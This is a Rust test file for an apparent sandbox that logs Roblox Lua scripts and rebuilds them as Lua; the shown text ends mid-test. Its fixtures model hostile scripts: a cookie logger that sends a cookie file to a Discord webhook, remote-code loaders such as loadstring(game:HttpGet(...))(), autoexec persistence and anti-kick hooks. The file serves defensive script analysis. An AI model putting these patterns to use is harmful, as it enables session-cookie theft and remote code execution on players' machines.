//! Reconstructor tests (DESIGN §12.3): goldens for the six SPEC examples
//! and edge cases, compile checks on every output, literal round trips,
//! name and budget limits, determinism, the self-check fallback, comment
//! safety, `Repeat`, and a seeded fuzz over random event streams.
//!
//! Goldens live in `lua_out/golden/*.lua`; `ENVLOG_BLESS=1` rewrites them.

use std::cell::Cell;
use std::path::PathBuf;

use super::*;
use crate::envlog::model::*;

thread_local! {
    /// Test seam: the statement with this seq is written broken (R5).
    pub static INJECT_BAD: Cell<Option<u64>> = const { Cell::new(None) };
}

// ------------------------------------------------------------------ builders

pub struct B {
    pub log: EnvLog,
    seq: u64,
}

impl B {
    pub fn new(name: &str) -> Self {
        let log = EnvLog {
            schema: SCHEMA_VERSION,
            run: "el_test".into(),
            script: ScriptInfo { name: name.into(), size: 2048, sha256: "ab12cd34ef56ab12cd34ef56".into(), source_shown: true },
            mode: ModeInfo::Sandbox { allow_network: false, fake_status: 200 },
            started_unix_ms: 1_798_520_400_000,
            duration_us: 3_200_000,
            threads: vec![ThreadInfo { tid: 1, parent: None, how: SpawnHow::Root, at: Caller::default(), func: Value::Nil, runs: 1, ended: None, simulated: None }],
            chunks: vec![],
            events: vec![],
            tail: vec![],
            flagged_after_cut: vec![],
            cut: None,
            counters: Counters::default(),
            flags: vec![],
            state: RunStateKind::Ended { reason: "script finished".into() },
            crypto: None,
            insights: None,
        };
        Self { log, seq: 0 }
    }

    pub fn ev(&mut self, tid: u32, line: i32, kind: EventKind) -> &mut Event {
        self.seq += 1;
        self.log.events.push(Event {
            seq: self.seq,
            t_us: self.seq * 1000,
            tid,
            cat: Category::Other,
            caller: Caller { chunk: 0, line, func: None, linedefined: 0, closure: None, within: None, hook: None },
            kind,
            flags: vec![],
            note: None,
            waited_us: None,
            errored: None,
        });
        self.log.events.last_mut().unwrap()
    }

    pub fn thread(&mut self, tid: u32, parent: u32, how: SpawnHow, func: Value) {
        self.log.threads.push(ThreadInfo { tid, parent: Some(parent), how, at: Caller::default(), func, runs: 1, ended: None, simulated: None });
    }

    pub fn flag(&mut self, flag: Flag, n: u64, label: &str) {
        self.log.flags.push(FlagCount { flag, n, first_seq: 1, label: label.into() });
    }
}

pub fn s(x: &str) -> Value {
    Value::str(x)
}
pub fn n(x: f64) -> Value {
    Value::num(x)
}

pub fn seg(name: &str, via: SegVia, class: &str) -> PathSeg {
    PathSeg { name: name.into(), via, class: class.into() }
}

pub fn inst(iref: &str, class: &str, path: Vec<PathSeg>) -> Value {
    let name = path.last().map(|p| p.name.clone()).unwrap_or_default();
    Value::Instance { iref: iref.into(), class: class.into(), name, path, in_datamodel: true, created_by_run: false }
}

pub fn svc(name: &str) -> Value {
    inst(&format!("iref:{name}"), name, vec![seg(name, SegVia::Service, name)])
}

pub fn child(parent: &Value, iref: &str, name: &str, class: &str, via: SegVia) -> Value {
    let Value::Instance { path, .. } = parent else { panic!() };
    let mut p = path.clone();
    p.push(seg(name, via, class));
    inst(iref, class, p)
}

pub fn func(vid: Vid, name: Option<&str>, line: i32, params: &[&str]) -> Value {
    Value::Func { vid, kind: FuncKind::Script, name: name.map(Into::into), line, params: params.iter().map(|p| p.to_string()).collect(), vararg: false }
}

pub fn method(class: &str, m: &str) -> Callee {
    Callee::Method { class: class.into(), method: m.into(), through_hook: false }
}
pub fn exec(name: &str) -> Callee {
    Callee::Executor { name: name.into(), alias: None }
}
pub fn builtin(name: &str) -> Callee {
    Callee::Builtin { name: name.into() }
}

pub fn call(callee: Callee, self_: Option<Value>, args: Vec<Value>, ret: Option<Vec<Value>>) -> EventKind {
    EventKind::Call { callee, self_, args, ret, api: None }
}

pub fn table(vid: Vid, array: Vec<Value>, hash: Vec<(&str, Value)>) -> Value {
    Value::Table { vid, array, hash: hash.into_iter().map(|(k, v)| (s(k), v)).collect(), more: 0, depth_cut: false, mt: None }
}

fn opts() -> LuaOptions {
    LuaOptions { date_utc: "2026-12-29 05:00 UTC".into(), ..Default::default() }
}

/// Render, and check the output compiles (with and without the guard).
pub fn render_ok(log: &EnvLog) -> LuaOutput {
    let o = opts();
    let out = render(log, &o);
    assert!(!out.fallback_used, "fallback used:\n{}", out.text);
    compile_ok(&out.text);
    let mut o2 = o.clone();
    o2.guard = false;
    let out2 = render(log, &o2);
    compile_ok(&out2.text);
    assert!(!out2.text.contains(GUARD_LINE));
    out
}

pub fn compile_ok(text: &str) {
    if let Err((line, msg)) = check::compile(text) {
        let ctx = line
            .map(|l| text.lines().enumerate().skip(l.saturating_sub(3)).take(5).map(|(i, t)| format!("{:>5} {t}", i + 1)).collect::<Vec<_>>().join("\n"))
            .unwrap_or_default();
        panic!("does not compile: {msg}\n{ctx}\n----\n{}", &text[..text.len().min(6000)]);
    }
}

fn golden(name: &str, text: &str) {
    let here = PathBuf::from(file!());
    let here = if here.is_absolute() { here } else { PathBuf::from(env!("CARGO_MANIFEST_DIR")).join(here.strip_prefix("rust-client").unwrap_or(&here)) };
    let path = here.parent().unwrap().join("golden").join(format!("{name}.lua"));
    if std::env::var("ENVLOG_BLESS").is_ok_and(|v| v == "1") {
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(&path, text).unwrap();
        return;
    }
    let want = std::fs::read_to_string(&path).unwrap_or_else(|_| panic!("missing golden {}; run with ENVLOG_BLESS=1", path.display()));
    if want != text {
        let diff: Vec<String> = want
            .lines()
            .zip(text.lines())
            .enumerate()
            .filter(|(_, (a, b))| a != b)
            .take(5)
            .map(|(i, (a, b))| format!("line {}:\n  want {a}\n  got  {b}", i + 1))
            .collect();
        panic!("golden {name} differs (ENVLOG_BLESS=1 to update):\n{}\n----\n{text}", diff.join("\n"));
    }
}

// ------------------------------------------------------- the six examples

/// Example 1: a shop script. Services, a remote fired with arguments, a
/// webhook, a file write, a spawned thread and a remote loader.
pub fn example_buy_remote() -> EnvLog {
    let mut b = B::new("buy.lua");
    let players = svc("Players");
    let lp = child(&players, "iref:lp", "LocalPlayer", "Player", SegVia::Index);
    let rs = svc("ReplicatedStorage");
    let remotes = child(&rs, "iref:remotes", "Remotes", "Folder", SegVia::Index);
    let buy = child(&remotes, "iref:buy", "Buy", "RemoteEvent", SegVia::Index);
    b.ev(1, 1, call(method("DataModel", "GetService"), Some(inst("iref:game", "DataModel", vec![])), vec![s("Players")], Some(vec![players.clone()])));
    b.ev(1, 2, EventKind::Index { target: players.clone(), key: "LocalPlayer".into(), value: lp.clone() });
    b.ev(1, 3, EventKind::Index { target: lp.clone(), key: "Name".into(), value: s("Builderman") }).flags = vec![Flag::Identity];
    for (item, k) in [("Sword", 1.0), ("Shield", 2.0)] {
        let e = b.ev(1, 5, call(method("RemoteEvent", "FireServer"), Some(buy.clone()), vec![s(item), n(k)], None));
        e.flags = vec![Flag::Remote];
        e.note = Some("sandbox: not sent".into());
    }
    let webhook = "https://discord.com/api/webhooks/123/abc";
    let e = b.ev(
        1,
        8,
        EventKind::Call {
            callee: exec("request"),
            self_: None,
            args: vec![Value::Table {
                vid: 10,
                array: vec![],
                hash: vec![
                    (s("Url"), s(webhook)),
                    (s("Method"), s("POST")),
                    (s("Body"), Value::Body { size: 412, sha256: "9f86d081884c7d659a2f".into(), url: None, text: None }),
                ],
                more: 0,
                depth_cut: false,
                mt: None,
            }],
            ret: Some(vec![table(11, vec![], vec![("StatusCode", n(200.0)), ("Success", Value::Bool { v: true })])]),
            api: Some(ApiDetail::Http {
                op: "request".into(),
                url: webhook.into(),
                method: "POST".into(),
                headers: vec![],
                cookies: vec![],
                body: None,
                added_by_rove: vec![],
                sent: false,
                fake: true,
                status: Some(200),
                resp_headers: vec![],
                resp_len: Some(0),
                resp_sha256: None,
                url_class: Some(UrlClass::Webhook),
            }),
        },
    );
    e.flags = vec![Flag::Webhook, Flag::Http];
    let big = Value::Str { s: "{\"autoBuy\":true,\"items\":[".into(), len: 2150, cut: true, sha256: Some("77aa88bb99cc".into()), taint: None, redacted: None, bin: false };
    b.ev(1, 9, call(exec("writefile"), None, vec![s("config.json"), big], None)).flags = vec![Flag::FileWrite];
    // task.spawn(function() ... end)
    b.thread(2, 1, SpawnHow::TaskSpawn, func(20, None, 42, &[]));
    b.ev(1, 42, call(builtin("task.spawn"), None, vec![func(20, None, 42, &[])], Some(vec![Value::Thread { tid: Some(2), vid: 21 }])));
    b.ev(1, 42, EventKind::Spawn { how: SpawnHow::TaskSpawn, child: 2, func: func(20, None, 42, &[]), delay_s: None, args: vec![] });
    b.ev(2, 43, call(builtin("task.wait"), None, vec![n(1.0)], Some(vec![n(1.0)]))).waited_us = Some(1_000_000);
    b.ev(2, 44, call(method("RemoteEvent", "FireServer"), Some(buy.clone()), vec![s("Potion"), n(3.0)], None)).flags = vec![Flag::Remote];
    // loadstring(game:HttpGet(url))()
    let url = "https://raw.githubusercontent.com/x/hub/main/loader.lua";
    let game = inst("iref:game", "DataModel", vec![]);
    b.ev(1, 50, call(method("DataModel", "HttpGet"), Some(game), vec![s(url)], Some(vec![Value::Body { size: 11_470, sha256: "ab12cd34ef560011".into(), url: Some(url.into()), text: None }])))
        .flags = vec![Flag::Http];
    let code = Value::Code { size: 11_470, sha256: "ab12cd34ef560011".into(), origin: CodeOrigin::Http { url: url.into() } };
    let chunk_fn = Value::Func { vid: 30, kind: FuncKind::LoadedChunk { chunk: 1 }, name: None, line: 0, params: vec![], vararg: true };
    b.ev(1, 50, call(exec("loadstring"), None, vec![code], Some(vec![chunk_fn]))).flags = vec![Flag::RemoteCode];
    b.ev(1, 50, EventKind::Load { chunk: 1, origin: CodeOrigin::Http { url: url.into() }, size: 11_470, sha256: "ab12cd34ef560011".into(), ok: true, error: None });
    b.ev(1, 50, call(Callee::ScriptFunc { vid: 30, name: None, line: 0 }, None, vec![], Some(vec![])));
    let e = b.ev(1, 3, call(builtin("print"), None, vec![s("hub loaded")], None));
    e.caller.chunk = 1;
    b.flag(Flag::Webhook, 1, "Discord webhook");
    b.flag(Flag::RemoteCode, 1, "Runs remote code");
    b.flag(Flag::FileWrite, 1, "Writes files");
    b.flag(Flag::Remote, 3, "Fires remotes");
    b.log
}

/// Example 2: a cookie logger. Reads a cookie file, sends it with a
/// redacted Cookie header and as base64, copies to the clipboard.
pub fn example_cookie_logger() -> EnvLog {
    let mut b = B::new("free-robux.lua");
    b.ev(1, 1, EventKind::GlobalRead { name: "syn".into(), value: Value::Nil });
    b.ev(1, 2, call(exec("isfile"), None, vec![s("cookies.txt")], Some(vec![Value::Bool { v: true }]))).flags = vec![Flag::Cookie];
    let red = Value::Str { s: "<rove:redacted cookie>".into(), len: 900, cut: false, sha256: None, taint: Some(Taint::File { path: "cookies.txt".into() }), redacted: Some(Redaction::Cookie), bin: false };
    b.ev(1, 3, call(exec("readfile"), None, vec![s("cookies.txt")], Some(vec![red.clone()]))).flags = vec![Flag::Cookie, Flag::FileRead];
    let enc = Value::Str { s: "X3xXQVJOSU5HOi1ETy1OT1Qt<rove:redacted cookie>".into(), len: 1200, cut: false, sha256: None, taint: None, redacted: Some(Redaction::Cookie), bin: false };
    b.ev(1, 4, call(exec("crypt.base64encode"), None, vec![red.clone()], Some(vec![enc.clone()]))).flags = vec![Flag::Cookie];
    let hook = "https://discord.com/api/webhooks/987/zzz";
    let headers = table(41, vec![], vec![("Cookie", s("<rove:redacted cookie>")), ("Content-Type", s("application/json"))]);
    let body = table(42, vec![], vec![("content", enc.clone()), ("user", s("Builderman"))]);
    let e = b.ev(
        1,
        6,
        EventKind::Call {
            callee: Callee::Executor { name: "request".into(), alias: Some("syn.request".into()) },
            self_: None,
            args: vec![table(40, vec![], vec![("Url", s(hook)), ("Method", s("POST")), ("Headers", headers), ("Body", body)])],
            ret: Some(vec![table(43, vec![], vec![("StatusCode", n(204.0))])]),
            api: Some(ApiDetail::Http {
                op: "request".into(),
                url: hook.into(),
                method: "POST".into(),
                headers: vec![("Cookie".into(), s("<rove:redacted cookie>"))],
                cookies: vec![],
                body: None,
                added_by_rove: vec!["Roblox-Id".into()],
                sent: false,
                fake: true,
                status: Some(200),
                resp_headers: vec![],
                resp_len: Some(0),
                resp_sha256: None,
                url_class: Some(UrlClass::Webhook),
            }),
        },
    );
    e.flags = vec![Flag::Cookie, Flag::Webhook, Flag::Exfil, Flag::Fingerprint, Flag::Http];
    e.note = Some("touched your cookie".into());
    b.ev(1, 9, EventKind::Call { callee: exec("setclipboard"), self_: None, args: vec![s("discord.gg/free")], ret: None, api: Some(ApiDetail::Clipboard { text: s("discord.gg/free"), forwarded: false }) })
        .flags = vec![Flag::Clipboard];
    b.flag(Flag::Cookie, 4, "Touched your cookie");
    b.flag(Flag::Webhook, 1, "Discord webhook");
    b.flag(Flag::Exfil, 1, "Sends your info");
    b.log
}

/// Example 3: an anti-kick hub. Hooks __namecall and Kick; its remote call
/// goes through its own hook; game code runs the hook.
pub fn example_hooks() -> EnvLog {
    let mut b = B::new("anti-kick.lua");
    let game = inst("iref:game", "DataModel", vec![]);
    let mt = table(50, vec![], vec![]);
    b.ev(1, 1, call(exec("getrawmetatable"), None, vec![game.clone()], Some(vec![mt.clone()]))).flags = vec![Flag::Metatable];
    let old = Value::Func { vid: 51, kind: FuncKind::C, name: Some("__namecall".into()), line: -1, params: vec![], vararg: true };
    let hookf = func(52, None, 3, &["self"]);
    let e = b.ev(
        1,
        3,
        EventKind::Call {
            callee: exec("hookmetamethod"),
            self_: None,
            args: vec![game.clone(), s("__namecall"), hookf.clone()],
            ret: Some(vec![old.clone()]),
            api: Some(ApiDetail::Hook { target: "game.__namecall".into(), hook: 52, line: 3 }),
        },
    );
    e.flags = vec![Flag::Hook, Flag::Tamper];
    let players = svc("Players");
    let lp = child(&players, "iref:lp", "LocalPlayer", "Player", SegVia::Index);
    let kick = Value::Func { vid: 53, kind: FuncKind::C, name: Some("Kick".into()), line: -1, params: vec![], vararg: true };
    b.ev(1, 10, EventKind::Index { target: lp.clone(), key: "Kick".into(), value: kick.clone() });
    let e = b.ev(
        1,
        10,
        EventKind::Call {
            callee: Callee::Executor { name: "hookfunction".into(), alias: Some("replaceclosure".into()) },
            self_: None,
            args: vec![kick.clone(), func(54, Some("noKick"), 10, &[])],
            ret: Some(vec![Value::Func { vid: 55, kind: FuncKind::C, name: Some("Kick".into()), line: -1, params: vec![], vararg: true }]),
            api: Some(ApiDetail::Hook { target: "Player.Kick".into(), hook: 54, line: 10 }),
        },
    );
    e.flags = vec![Flag::Hook, Flag::Tamper];
    let rs = svc("ReplicatedStorage");
    let ev = child(&rs, "iref:ac", "AntiCheat", "RemoteEvent", SegVia::WaitForChild { timeout: Some(10.0) });
    let e = b.ev(1, 14, EventKind::Call { callee: Callee::Method { class: "RemoteEvent".into(), method: "FireServer".into(), through_hook: true }, self_: Some(ev.clone()), args: vec![s("ok")], ret: None, api: None });
    e.flags = vec![Flag::Remote];
    b.ev(1, 14, EventKind::HookRun { hook: 52, method: Some("FireServer".into()), from_game: 120, from_script: 1, passed_through: 118 }).flags = vec![Flag::Hook];
    b.log.counters.hook_runs.push(HookRunCount { hook: 52, method: Some("__namecall".into()), from_game: 420, from_script: 1, passed_through: 400 });
    b.flag(Flag::Hook, 3, "Hooks functions");
    b.flag(Flag::Tamper, 2, "Changes game code");
    b.log
}

/// Example 4: threads and connections. A Heartbeat handler with several
/// runs, a coroutine, a delayed task that errors, and a Disconnect.
pub fn example_threads() -> EnvLog {
    let mut b = B::new("threads.lua");
    let rsv = svc("RunService");
    let hb = Value::Signal { owner: Box::new(rsv.clone()), event: "Heartbeat".into() };
    let handler = func(60, Some("onBeat"), 5, &["dt"]);
    let conn = Value::Conn { vid: 61 };
    b.ev(1, 4, call(method("RBXScriptSignal", "Connect"), Some(hb.clone()), vec![handler.clone()], Some(vec![conn.clone()])));
    b.ev(1, 4, EventKind::Connect { signal: hb.clone(), how: ConnectHow::Connect, func: handler.clone(), conn: conn.clone() });
    let cam = child(&svc("Workspace"), "iref:cam", "CurrentCamera", "Camera", SegVia::Index);
    for (k, tid) in [3u32, 4, 5].into_iter().enumerate() {
        b.thread(tid, 1, SpawnHow::Callback, handler.clone());
        b.ev(tid, 6, EventKind::Index { target: cam.clone(), key: "CFrame".into(), value: Value::Dt { ty: "CFrame".into(), nums: vec![0.0, 10.0, k as f64, 1.0, 0.0, 0.0, 0.0, 1.0, 0.0, 0.0, 0.0, 1.0], text: None, parts: vec![] } });
        b.ev(tid, 7, call(builtin("print"), None, vec![s("beat")], None));
    }
    b.thread(6, 1, SpawnHow::CoroutineCreate, func(62, None, 12, &["a"]));
    b.ev(1, 12, call(builtin("coroutine.create"), None, vec![func(62, None, 12, &["a"])], Some(vec![Value::Thread { tid: Some(6), vid: 63 }])));
    b.ev(1, 12, EventKind::Spawn { how: SpawnHow::CoroutineCreate, child: 6, func: func(62, None, 12, &["a"]), delay_s: None, args: vec![] });
    b.ev(1, 15, EventKind::Resume { child: 6, args: vec![n(1.0)] });
    b.ev(6, 13, EventKind::Yield { values: vec![n(2.0)] });
    b.ev(1, 16, EventKind::Resume { child: 6, args: vec![] });
    b.ev(6, 14, EventKind::ThreadEnd { result: ThreadResult::Returned { values: vec![s("done")] } });
    b.thread(7, 1, SpawnHow::TaskDelay, func(64, None, 20, &[]));
    b.ev(1, 20, EventKind::Spawn { how: SpawnHow::TaskDelay, child: 7, func: func(64, None, 20, &[]), delay_s: Some(2.5), args: vec![] });
    b.ev(7, 21, EventKind::Error { message: "attempt to index nil with 'Humanoid'".into(), uncaught: true, traceback_line: Some(21) }).flags = vec![Flag::Error];
    b.ev(7, 21, EventKind::ThreadEnd { result: ThreadResult::Errored { message: "attempt to index nil with 'Humanoid'".into() } });
    b.ev(1, 30, call(method("RBXScriptConnection", "Disconnect"), Some(conn.clone()), vec![], None));
    b.log
}

/// Example 5: persistence and teleport. A getgenv() guard, an autoexec
/// file, queue_on_teleport and a teleport.
pub fn example_persistence() -> EnvLog {
    let mut b = B::new("server-hop.lua");
    b.ev(1, 1, EventKind::EnvRead { table: EnvTable::Genv, key: s("HopLoaded"), value: Value::Nil }).flags = vec![Flag::Env];
    b.ev(1, 2, EventKind::EnvWrite { table: EnvTable::Genv, key: s("HopLoaded"), value: Value::Bool { v: true } }).flags = vec![Flag::Persistence, Flag::Env];
    b.ev(1, 3, EventKind::EnvWrite { table: EnvTable::Genv, key: s("Settings"), value: table(70, vec![n(1.0), n(2.0)], vec![("minPlayers", n(5.0)), ("2nd key", s("x"))]) });
    b.ev(1, 5, EventKind::Call { callee: exec("writefile"), self_: None, args: vec![s("autoexec/hop.lua"), s("loadstring(game:HttpGet('https://x/hop'))()")], ret: None, api: Some(ApiDetail::File { op: "write".into(), path: "autoexec/hop.lua".into(), size: Some(44), sha256: Some("c0ffee".into()), head: None }) })
        .flags = vec![Flag::FileWrite, Flag::Persistence];
    let code = Value::Code { size: 64, sha256: "deadbeef".into(), origin: CodeOrigin::Literal { text: None } };
    b.ev(1, 6, call(Callee::Executor { name: "queue_on_teleport".into(), alias: Some("queueonteleport".into()) }, None, vec![code], None)).flags = vec![Flag::Persistence];
    let ts = svc("TeleportService");
    let players = svc("Players");
    let lp = child(&players, "iref:lp", "LocalPlayer", "Player", SegVia::Index);
    b.ev(1, 7, call(method("DataModel", "GetService"), Some(inst("iref:game", "DataModel", vec![])), vec![s("TeleportService")], Some(vec![ts.clone()])));
    let e = b.ev(1, 8, EventKind::Call { callee: method("TeleportService", "TeleportToPlaceInstance"), self_: Some(ts.clone()), args: vec![n(606849621.0), s("8f1c-job"), lp.clone()], ret: None, api: Some(ApiDetail::Teleport { place_id: Some(606849621), job_id: Some("8f1c-job".into()), performed: false }) });
    e.flags = vec![Flag::Teleport];
    b.flag(Flag::Persistence, 3, "Stays after you leave");
    b.flag(Flag::Teleport, 1, "Teleports you");
    b.log
}

/// Example 6: spam and the cut. A remote fired 5,000 times with the same
/// arguments (Repeat), an ESP property loop, then the event cap with a
/// flagged write after it.
pub fn example_spam_cut() -> EnvLog {
    let mut b = B::new("spam.lua");
    let rs = svc("ReplicatedStorage");
    let click = child(&rs, "iref:click", "Click", "RemoteEvent", SegVia::FindFirstChild);
    b.ev(1, 3, EventKind::Repeat {
        site: Site { chunk: 0, line: 3, pc: 10 },
        of: Box::new(call(method("RemoteEvent", "FireServer"), Some(click.clone()), vec![s("click"), n(1.0)], None)),
        n: 5000,
        first_seq: 1,
        last_seq: 5000,
        first: None,
        varied: false,
    })
    .flags = vec![Flag::RemoteSpam, Flag::Remote];
    let line = Value::Userdata { vid: 80, ty: "Line".into() };
    b.ev(1, 6, call(Callee::Executor { name: "Drawing.new".into(), alias: None }, None, vec![s("Line")], Some(vec![line.clone()])));
    b.ev(1, 7, EventKind::Repeat {
        site: Site { chunk: 0, line: 7, pc: 20 },
        of: Box::new(EventKind::NewIndex { target: line.clone(), key: "From".into(), value: Value::Dt { ty: "Vector2".into(), nums: vec![100.5, 200.25], text: None, parts: vec![] }, old: None }),
        n: 3600,
        first_seq: 3,
        last_seq: 99_000,
        first: None,
        varied: false,
    });
    for k in 0..3 {
        b.ev(1, 9, call(builtin("print"), None, vec![s("tick")], None));
        let _ = k;
    }
    b.log.cut = Some(CutInfo { at_seq: 100_001, at_t_us: 61_000_000, reason: "event cap 100,000 reached".into(), kept: 100_000, total: 160_000, top_after: vec![("Click:FireServer".into(), 59_000)] });
    b.log.counters.after_cut = vec![("Click:FireServer".into(), Some(Flag::RemoteSpam), 59_000), ("writefile".into(), Some(Flag::FileWrite), 1)];
    b.log.counters.quiet = vec![("math.random".into(), 12_000), ("Vector2.new".into(), 7200)];
    b.log.counters.repeats = vec![(Site { chunk: 0, line: 3, pc: 10 }, 5000)];
    b.log.flagged_after_cut.push(Event {
        seq: 140_000,
        t_us: 80_000_000,
        tid: 1,
        cat: Category::Files,
        caller: Caller { chunk: 0, line: 12, func: None, linedefined: 0, closure: None, within: None, hook: None },
        kind: call(exec("writefile"), None, vec![s("log.txt"), s("clicked 9000 times")], None),
        flags: vec![Flag::FileWrite],
        note: None,
        waited_us: None,
        errored: None,
    });
    b.flag(Flag::RemoteSpam, 2, "Spams a remote");
    b.flag(Flag::FileWrite, 1, "Writes files");
    b.log
}

#[test]
fn golden_1_buy_remote() {
    let out = render_ok(&example_buy_remote());
    golden("1-buy-remote", &out.text);
    let t = &out.text;
    assert!(t.contains("local Players = game:GetService(\"Players\")"), "{t}");
    assert!(t.contains("local LocalPlayer = Players.LocalPlayer"), "{t}");
    assert!(t.contains("Buy:FireServer(\"Sword\", 1)"), "{t}");
    assert!(t.contains("!! webhook"), "{t}");
    assert!(t.contains("task.spawn(function()"), "{t}");
    assert!(t.contains("loadstring(body)"), "{t}");
    assert!(t.contains("<rove:body 412 B sha256:"), "{t}");
    assert_eq!(t.lines().nth(1), Some(GUARD_LINE));
}

#[test]
fn golden_2_cookie_logger() {
    let out = render_ok(&example_cookie_logger());
    golden("2-cookie-logger", &out.text);
    assert!(out.text.contains("!! cookie"));
    assert!(out.text.contains("syn.request("));
}

#[test]
fn golden_3_hooks() {
    let out = render_ok(&example_hooks());
    golden("3-hooks", &out.text);
    assert!(out.text.contains("through your __namecall hook"));
    assert!(out.text.contains("replaceclosure("));
}

#[test]
fn golden_4_threads() {
    let out = render_ok(&example_threads());
    golden("4-threads", &out.text);
    let t = &out.text;
    assert!(t.contains(".Heartbeat:Connect(function(dt)"), "{t}");
    assert!(t.contains("with the same calls"), "{t}");
    assert!(t.contains("coroutine.resume(co, 1)"), "{t}");
    assert!(t.contains("heartbeatConn:Disconnect()"), "{t}");
    assert!(t.contains("task.delay(2.5, function()"), "{t}");
}

#[test]
fn golden_5_persistence() {
    let out = render_ok(&example_persistence());
    golden("5-persistence", &out.text);
    assert!(out.text.contains("getgenv().HopLoaded = true"));
    assert!(out.text.contains("[\"2nd key\"] = \"x\""));
}

#[test]
fn golden_6_spam_cut() {
    let out = render_ok(&example_spam_cut());
    golden("6-spam-cut", &out.text);
    let t = &out.text;
    assert!(t.contains("for _ = 1, 5000 do"), "{t}");
    assert!(t.contains("x3600 (last value shown)"), "{t}");
    assert!(t.contains("===== cut: event cap 100,000 reached"), "{t}");
    assert!(t.contains("writefile(\"log.txt\""), "{t}");
    assert!(t.contains("for _ = 1, 3 do print(\"tick\") end"), "{t}");
}

// ---------------------------------------------------------------- R2 literals

#[cfg(feature = "rust-host")]
#[test]
fn r2_literals_round_trip() {
    use super::literal::{lua_bytes, lua_string, num, num32};
    let lua = mlua::Lua::new();
    for v in [0.0, -0.0, 1.0, -1.5, 0.1, 1e300, -1e-300, 123456789.125, f64::MAX, f64::MIN_POSITIVE, 9.007199254740993e15] {
        let got: f64 = lua.load(format!("return {}", num(v))).eval().unwrap();
        assert_eq!(got.to_bits(), v.to_bits(), "{v} -> {}", num(v));
    }
    let nan: f64 = lua.load(format!("return {}", num(f64::NAN))).eval().unwrap();
    assert!(nan.is_nan());
    let inf: f64 = lua.load(format!("return {}", num(f64::NEG_INFINITY))).eval().unwrap();
    assert_eq!(inf, f64::NEG_INFINITY);
    for f in [0.1f32, 1.0 / 3.0, 16_777_217.0, -2.5e-8, 3.4e38] {
        let got: f64 = lua.load(format!("return {}", num32(f as f64))).eval().unwrap();
        assert_eq!(got as f32, f, "{f} -> {}", num32(f as f64));
    }
    for text in ["", "plain", "quote\" back\\ nl\n cr\r tab\t", "]]--[[", "\u{202e}bidi\u{2066}", "nul\0end", "emoji 🙂 ünïcode"] {
        let got: mlua::LuaString = lua.load(format!("return {}", lua_string(text))).eval().unwrap();
        assert_eq!(&*got.as_bytes(), text.as_bytes());
    }
    let bytes: Vec<u8> = (0..=255u8).collect();
    let got: mlua::LuaString = lua.load(format!("return {}", lua_bytes(&bytes))).eval().unwrap();
    assert_eq!(&*got.as_bytes(), &bytes[..]);
}

#[test]
fn r2_bin_strings_and_specials_render() {
    use base64::Engine as _;
    let mut b = B::new("bin.lua");
    let raw = vec![0u8, 1, 2, 255, b'"', b'\n'];
    let bin = Value::Str { s: base64::engine::general_purpose::STANDARD.encode(&raw), len: 6, cut: false, sha256: None, taint: None, redacted: None, bin: true };
    b.ev(1, 1, call(builtin("print"), None, vec![bin, n(f64::NAN), n(-0.0), n(f64::INFINITY), Value::Dt { ty: "Vector3".into(), nums: vec![0.1f32 as f64, -0.0, 1e10], text: None, parts: vec![] }], None));
    let out = render_ok(&b.log);
    assert!(out.text.contains("print(\"\\x00\\x01\\x02\\xFF\\\"\\n\", 0/0, -0, math.huge, Vector3.new(0.1, -0, 10000000000))"), "{}", out.text);
}

// ---------------------------------------------------------------- R3 names

#[test]
fn r3_names_collide_cleanly() {
    let mut b = B::new("names.lua");
    let ws = svc("Workspace");
    // Instances named like keywords, globals, executor names, and twice the same name.
    let names = ["end", "game", "request", "Players", "Players", "R", "1st", "a b", "", "_"];
    let mut vals = Vec::new();
    for (i, nm) in names.iter().enumerate() {
        let v = child(&ws, &format!("iref:n{i}"), nm, "Part", SegVia::Index);
        b.ev(1, 1, EventKind::Index { target: ws.clone(), key: nm.to_string(), value: v.clone() });
        vals.push(v);
    }
    b.ev(1, 2, EventKind::GlobalWrite { name: "Players".into(), value: n(1.0) });
    for v in &vals {
        b.ev(1, 3, call(method("Part", "Destroy"), Some(v.clone()), vec![], None));
    }
    let out = render_ok(&b.log);
    let t = &out.text;
    assert!(!t.contains("local end ="), "{t}");
    assert!(!t.contains("local game ="), "{t}");
    assert!(!t.contains("local request ="), "{t}");
    assert!(!t.contains("local Players ="), "Players is a global the script writes: {t}");
    assert!(t.contains("local end_ = Workspace[\"end\"]"), "{t}");
    assert!(t.contains("local Workspace = game:GetService(\"Workspace\")"), "{t}");
}

#[test]
fn r3_local_budget_overflows_into_r() {
    let mut b = B::new("many.lua");
    let ws = svc("Workspace");
    let mut parts = Vec::new();
    for i in 0..400 {
        let v = child(&ws, &format!("iref:p{i}"), &format!("Part{i}"), "Part", SegVia::Index);
        b.ev(1, 1, EventKind::Index { target: ws.clone(), key: format!("Part{i}"), value: v.clone() });
        parts.push(v);
    }
    for v in &parts {
        b.ev(1, 2, EventKind::NewIndex { target: v.clone(), key: "Transparency".into(), value: n(1.0), old: None });
    }
    let out = render_ok(&b.log);
    assert!(out.text.contains("R.Part399 = "), "{}", &out.text[..3000]);
    assert!(out.text.contains("local R = {}"));
}

#[test]
fn r3_upvalue_budget_across_nested_blocks() {
    let mut b = B::new("upvalues.lua");
    let ws = svc("Workspace");
    let mut parts = Vec::new();
    for i in 0..140 {
        let v = child(&ws, &format!("iref:p{i}"), &format!("Part{i}"), "Part", SegVia::Index);
        b.ev(1, 1, EventKind::Index { target: ws.clone(), key: format!("Part{i}"), value: v.clone() });
        parts.push(v);
    }
    // Conns (not derivable) bound at the top, used inside nested spawns.
    let mut conns = Vec::new();
    for i in 0..140u32 {
        let c = Value::Conn { vid: 1000 + i };
        let sig = Value::Signal { owner: Box::new(parts[i as usize].clone()), event: "Touched".into() };
        b.ev(1, 2, EventKind::Connect { signal: sig, how: ConnectHow::Connect, func: func(5000 + i, None, 2, &[]), conn: c.clone() });
        conns.push(c);
    }
    // Three nested spawns; the innermost uses every part and conn (280 > 180 upvalues).
    let mut parent = 1;
    for t in 2..5u32 {
        b.thread(t, parent, SpawnHow::TaskSpawn, func(9000 + t, None, 3, &[]));
        b.ev(parent, 3, EventKind::Spawn { how: SpawnHow::TaskSpawn, child: t, func: func(9000 + t, None, 3, &[]), delay_s: None, args: vec![] });
        parent = t;
    }
    for (p, c) in parts.iter().zip(conns.iter()) {
        b.ev(4, 4, EventKind::NewIndex { target: p.clone(), key: "Anchored".into(), value: Value::Bool { v: true }, old: None });
        b.ev(4, 5, call(method("RBXScriptConnection", "Disconnect"), Some(c.clone()), vec![], None));
    }
    let out = render_ok(&b.log);
